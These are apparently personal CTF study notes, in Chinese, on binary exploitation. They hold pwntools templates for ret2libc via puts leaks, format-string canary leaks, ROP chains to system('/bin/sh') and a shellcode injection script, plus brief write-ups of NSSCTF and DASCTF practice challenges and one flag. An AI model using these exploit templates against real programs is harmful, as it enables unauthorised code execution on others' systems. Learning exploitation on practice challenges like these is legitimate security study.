
```
64 位
有暂存器\寄存器, 也有栈,

RELRO 保护 ELF 程序的数据段, 

如果显示保护为 Partial RELRO 部分保护, 那么我们就可以使用 用 plt. got. 里面的 puts 如果有这个的话, 我们就可以用

from pwn import * 
from LibcSearcher import LibcSearcher

q = remote(...)
elf = ELF('程序地址')
puts_gots = elf.got['puts']
puts_plt = elf.plt['puts']
payload = b'a' * (...) + p64(ret) + p64(pop_rdi_ret) + p64(puts_gots) + p64(puts_plt) + (返回地址, 一般都是 main 或者你的输入函数).
q.sendline(payload)

leak_puts = u64(q.recvline().strip().ljust(8, b'\x00'))
libc_v = LibcSearcher("puts", leak_puts)

libc_base = leak_puts - libc_v.dump("puts")
sys_ = libc_base + libc_v.dump("system")
bin_sh_ = libc_base + libc_v.dump("str_bin_sh")

payload = b'a' * (...) + p64(ret) + p64(pop_rdi_ret) + p64(bin_sh_) + p64(sys_)

得到puts的真实地址, 然后将这个真实地址和当前得到的地址相减, 得到偏移量.


STACK CANARY 防篡改保护, 

它会在程序结束前 检查有没有被篡改, 所以我们需要得到他的 防篡改的地址, 
我们就需要用 printf 去泄露这个 canary 的位置. 用 gdb 输入 aaaa.%p.%p.%p.%p.%p.%p.%p.%p.
然后找 aaaa 的16进制编码是在第几个位置, 比如说是 6
可以直接复制, 也可以写脚本.

payload = b'aaaa.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.'
p.sendline(payload)
leak = p.recvline().strip().split(b'.')
canary = int(leak[6], 16)

这样就得到了我们的canary的地址, 然后我们继续构造payload, 一般来说会给你两次输入输出机会.
注意我们要先写 canary 再写 b'a' * 8 覆盖 rbp.

payload = b'a' * (...) + p64(canary) + b'a' * 8 + p64(ret) + p64(pop_rdi_ret) + p64(bin_sh) + p64(system_)


NX 堆栈不可执行, 

这个开启之后，如果后门函数直接用不影响. 
如果没有后门函数，有system等, 以及 bin/sh 的地址, 
用 pop rdi ; ret 将其推入暂存器, 
然后payload = b'a' * (...) + ret + pop_rdi_ret + bin_sh + system_

但是如果什么都没有, 只有 puts 等, 我们就需要要使用 puts 来得到真实地址, 然后泄露真实地址, 然后再计算偏移量.... 这一部分就会和 RELRO 重定向部分的写的相同,
payload = b'a' * (...) + p64(ret) + p64(pop_rdi_ret) + p64(bin_sh_) + p64(sys_)


PIE 动态内存保护, 

如果开启了这个就意味着我们在 ida 得到的地址, 并不是真实的地址, 我们需要用 puts
再次泄露puts在libc种的偏移, 
然后计算偏移量leak_puts(我们从程序种得到的地址) - libc_v.dump("puts")(从libc版本中得到的地址);
这部分和RELRO 重定向部分的写的相同.



32位
32 位程序没有寄存器, 只能通过栈传输地址

RELRO 保护 ELF 程序的数据段, 

from pwn import * 
from LibcSearcher import LibcSearcher

q = remote(...)
elf = ELF('...')
puts_got = elf.got['puts']
puts_plt = elf.plt['puts']

payload = b'a' * (...) + p32(puts_plt) + p32(main_addr) +  p32(puts_got)
q.sendline(payload)

leak_puts = u32(q.recvline().strip().ljust(4, b'\x00'))

libc_v = LibcSearcher("puts", leak_puts)
libc_base = leak_puts - libc_v.dump("puts")
sys_ = libc_base + libc_v.dump("system")
bin_sh_ = libc_base + libc_v.dump("str_bin_sh")

payload = b'a' * (...) + p32(sys_) + p32(1) + p32(bin_sh_)


STACK CANARY 防篡改保护, 

payload = b'aaaa.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.'
q.senline(payload)
leak = q.recvline().strip().split(b'.')
canary = int(leak[6], 16)

payload = b'a' * (...) + p32(canary) + p32(b'b' * 4) + p32(sys_) + p32(1) + p32(bin_sh_)


NX 堆栈不可执行,

payload = b'a' * (...) + p32(sys_) + p32(1) + p32(bin_sh_)


PIE 动态内存保护, 

这个和 RELRO 重定向一样.


```


题目
```
[[SWPUCTF 2021 新生赛]nc签到 - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/389)
# [SWPUCTF 2021 新生赛]nc签到
```

```
nc 链接后
注意到禁用了 空格, ls, ${IFS}, 等等
但是没有禁用 bash 那么我们就新开一个终端 来进行读取
bash
cat flag
```




题目
```
[[SWPUCTF 2021 新生赛]gift_pwn - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/390)
# [SWPUCTF 2021 新生赛]gift_pwn
```

```
检查得知是 64 位程序， 那么我们查看ida 编写脚本
```

![[Pasted image 20261020175536.png]]

![[Pasted image 20261020175545.png]]

![[Pasted image 20261020175602.png]]




题目

```
https://www.nssctf.cn/problem/3875
[LitCTF 2023]只需要nc一下~
```

![[Pasted image 20261020175851.png]]




题目

```
https://www.nssctf.cn/problem/100
[CISCN 2019华北]PWN1
```

```
注意到源代码中，我们不可能通过传入数据，使得v2满足条件，所以，我们需要找到system('cat /flag')的可执行段，
这里要注意，我们如果直接看地址视图会发现cat /flag

但是这不是我们想要的，因为这个是 .rodata 是只读的， 我们需要找 .text 可执行段
```

![[Pasted image 20261020182042.png]]

```
那么，我们就用这个地址
```

![[Pasted image 20261020182145.png]]

```
那么我们构造这个payload就相当于直接cat /flag
```

![[Pasted image 20261020183034.png]]

```
还有一个方法，我们在字符串表中可找到 11.28125的地址 0x41348000
但是如果我们要传入这个地址，我们需要在传入地址时 -0x4
```

![[Pasted image 20261020183152.png]]

![[Pasted image 20261020183201.png]]

![[Pasted image 20261020183928.png]]





题目

```
[[NISACTF 2022]ReorPwn? - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2158)
```

```
检查，发现fun函数的功能是逆序，我们其实可以使用 编译器来快速得到结果， 当然也可也读
```

![[Pasted image 20261020184756.png]]


```
那ls知道路径后直接写就行了
```

![[Pasted image 20261020185344.png]]



题目

```
https://www.nssctf.cn/problem/2633
[SWPUCTF 2022 新生赛]Does your nc work？
```

```
nc 后得到一堆目录, 这里直接给目录 nss/ctf/flag
注意特殊的文件名查找即可
```



题目

```
[[BJDCTF 2020]babystack - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/705)
```

![[Pasted image 20261020191712.png]]

```
注意到这里的逻辑是显示读一次范围，然后在读取buf中的0到上次读取的范围。
那么我们先需要构造好payload 然后把 这个payload的长度输入后，再输入payload
```

![[Pasted image 20261020191839.png]]






题目

```
[[BJDCTF 2020]babystack2.0 - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/709)
```

```
我们可以往里面输入-1, 使得 nbytes 无穷大，那么就可随便写
```

![[Pasted image 20261020193233.png]]

![[Pasted image 20261020193249.png]]

![[Pasted image 20261020193344.png]]




题目

```
[[HNCTF 2022 Week1]easync - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2928)
```

![[Pasted image 20261020195703.png]]



```
[[HNCTF 2022 Week1]easync - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2928)
```

![[Pasted image 20261021070103.png]]

![[Pasted image 20261021070113.png]]




题目

```
https://www.nssctf.cn/problem/3487
[HGAME 2023 week1]test_nc
```

![[Pasted image 20261021070254.png]]




题目
```
[[NISACTF 2022]ezstack - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2057)
```

```
打开ida, 没有后门程序，那么我们注意到有plt_system，以及字符表中的bin/sh
那payload = b'a' * (4 + 0x48) + system + 返回地址 + bin/sh

注意这里的返回地址不能为空，所以我们随便写个 p32(1)
```

![[Pasted image 20261021072513.png]]





题目

```
[[watevrCTF 2019]Voting Machine 1 - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/85)
```

![[Pasted image 20261021073547.png]]

```
虽然这里的反编译没有输出flag，但是实际运行时，这里的stream应该是已经输出了的。
这个我们只能试
```

![[Pasted image 20261021073649.png]]




题目

```
[[HNCTF 2022 Week1]easyoverflow - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2941)
```

![[Pasted image 20261021094442.png]]

```
注意到v4和v5的地址相邻，我们直接栈溢出即可，
44 + 随便一个字符将原来v5的值覆盖掉
```

![[Pasted image 20261021094527.png]]

```
还有一种思路就是直接找system的地址，
```

![[Pasted image 20261021094754.png]]

![[Pasted image 20261021094845.png]]




题目

```
[[NISACTF 2022]ezpie - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2059)
```

![[Pasted image 20261021101325.png]]

![[Pasted image 20261021101337.png]]

```
注意到这里的main是会输出地址的，所以我们需要读取这个地址，因为这个main在运行时肯定不是和ida得到的地址相同。
然后计算偏移量，添加偏移，得到flag
```

![[Pasted image 20261021101527.png]]





题目

```
[[NSSCTF 2022 Spring Recruit]R3m4ke? - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2141)
```


![[Pasted image 20261021102127.png]]




题目

```
[[GFCTF 2021]where_is_shell - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/889)
```

```
这个题很经典
```

![[Pasted image 20261021102726.png]]

```
开了部分重定向，没有开栈保护（可以用栈溢出），nx栈堆不可执开了（不能直接写入sahellcode直接得到权限），pie地址随机化没开（也就是说我们不用在运行是看main地址），
```

![[Pasted image 20261021103638.png]]

![[Pasted image 20261021104451.png]]

![[Pasted image 20261021104508.png]]
![[Pasted image 20261021104521.png]]

```
那么payload为
ret_ = 0x400416
pop_rdi_ret_ = 0x4005e3
b'a' * (0x10 + 0x8) + p64(ret_) + p64(pop_rdi_ret_) + p64(bin/sh) + p64(system) 

bin/sh 在 ida 标红处 我们可以查看他的二进制汇编24 30
解码得到为"0" 那么这就相当于 bin/sh， 那么我们得到了 bin/sh 地址

x/[数量][格式][单位] 地址
c : 以 ascii 显示
b : 每单元 1 字节
x/10cb 地址, 就可以查看地址的10个字节的ascii值

注意这里得到bin/sh 后要检查 开头是不是 $0 \0 如果不是 我们就要 + 1 或 + x 来使得
$0 \0 为开头
```

![[Pasted image 20261021105317.png]]

![[Pasted image 20261021111517.png]]

![[Pasted image 20261021111336.png]]



题目

```
[CTF²](https://ctf2.dasctf.com/dashboard/practice/b9bbb32f-f186-458f-b90b-12440c0f6aea?tab=challenges&solved=false&returnTo=%2Fdashboard%2Fpractice%3Fview%3Dmy&challenge=0b7a56af-fd89-47eb-88b6-878380690c54)
wustctf2020_getshell
```

```
发现有后门函数, 直接写Payload发现长度刚刚好.
payload = b'a' * (0x18 + 0x4) + p32(0x084851B)
```

![[Pasted image 20261101195001.png]]




题目

```
[CTF²](https://ctf2.dasctf.com/dashboard/practice/b9bbb32f-f186-458f-b90b-12440c0f6aea?tab=challenges&solved=false&returnTo=%2Fdashboard%2Fpractice%3Fview%3Dmy&challenge=c4f808f9-a1ef-4940-99e2-7da3205b26bd)
wustctf2020_getshell_2

发现和上一道题好像一样, 


shell	.text	0804851B	00000019	0000000C		R	.	.	.	.	.	B	.	.	.
payload = b'a' * (0x18 + 0x4) + p32(0x0804851B)
但是不行, 长度超了.
重新构造payload, 找 system 地址 
```

![[Pasted image 20261101200311.png]]

![[Pasted image 20261101200341.png]]

![[Pasted image 20261101200432.png]]

```
0x08048650 + 32 这个是 'sh' 的地址
我峨嵋你从左往右数, 第 32 个 是 s, 所以 sh 的地址是 0x08048650 + 32

构造 payload: b'a' * (0x18 + 0x4) + p32(system地址) + p32(sh的地址)
```

![[Pasted image 20261101200928.png]]




题目

```
[CTF²](https://ctf2.dasctf.com/dashboard/practice/b9bbb32f-f186-458f-b90b-12440c0f6aea?tab=challenges&solved=false&returnTo=%2Fdashboard%2Fpractice%3Fview%3Dmy&challenge=7a9c0e95-f139-4e5b-b8b8-d2cd4bde3ca3)
repeater
```

```
检查, 得知没有看PIE 那么我们就需要得到carry地址, 因为在每次结束后有检查
```

![[Pasted image 20261101203113.png]]

```
我们需要溢出然后用 recvuntil 获取carry 的地址, 然后 再返回到main, 
后 我们需要 ret 和 pop rdi 推到暂存器 中, 再进行提权
```

![[Pasted image 20261101204314.png]]

![[Pasted image 20261101204322.png]]

```
0x00000000004005f9 : ret
0x0000000000400933 : pop rdi ; ret


这个有点难，先跳过
```




题目

```
[CTF²](https://ctf2.dasctf.com/dashboard/practice/b9bbb32f-f186-458f-b90b-12440c0f6aea?tab=challenges&solved=false&returnTo=%2Fdashboard%2Fpractice%3Fview%3Dall&challenge=e98179bc-f682-4947-a414-413676902f80)
jarvisoj_level2_x64
```

![[Pasted image 20261104120930.png]]

![[Pasted image 20261104120936.png]]

![[Pasted image 20261104120941.png]]

![[Pasted image 20261104120953.png]]

![[Pasted image 20261104120833.png]]

```
因为这个是 64 位程序, 我们如果要调用 system 等函数就需要 pop rdi; ret 来将地址推入到暂存器.
```




题目

```
[[HNCTF 2022 Week1]ret2shellcode - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2934)

发现是初始化了一段可读可写可执行的地址, 我们要办法往这里面写东西.

双击进入这个地址, 发现里面居然有一个 数组 buff, 在这段上, 那我们是不是可以往 buff 里面存数据.

那我们往 buff 里面写 bin/sh 的机械码.

shell_ = asm(shellcraft.amd64.sh())
记得补全, 使用 shell_.ljust((0x100 + 0x8), b'a') + buff的地址
这样 函数返回 -> 跳到buff执行bin/sh -> 得到shell权限

需要在 linux 上跑, win 上没有 asm 解析器好像.
用机器码, 
q = remote(...)
shell_ = asm(shellcraft.amd64.sh())
buff = 0x4040A0
payload = shell_.ljust((0x100 + 0x8), b'a') + p64(buff)
q.sendline(payload)
q.interactive()

得到flag
nssctf{W@rn1ng,Sh31lc0de_inj3ct3r!!!}
```

![[Pasted image 20261118103253.png]]

![[Pasted image 20261118103522.png]]



 

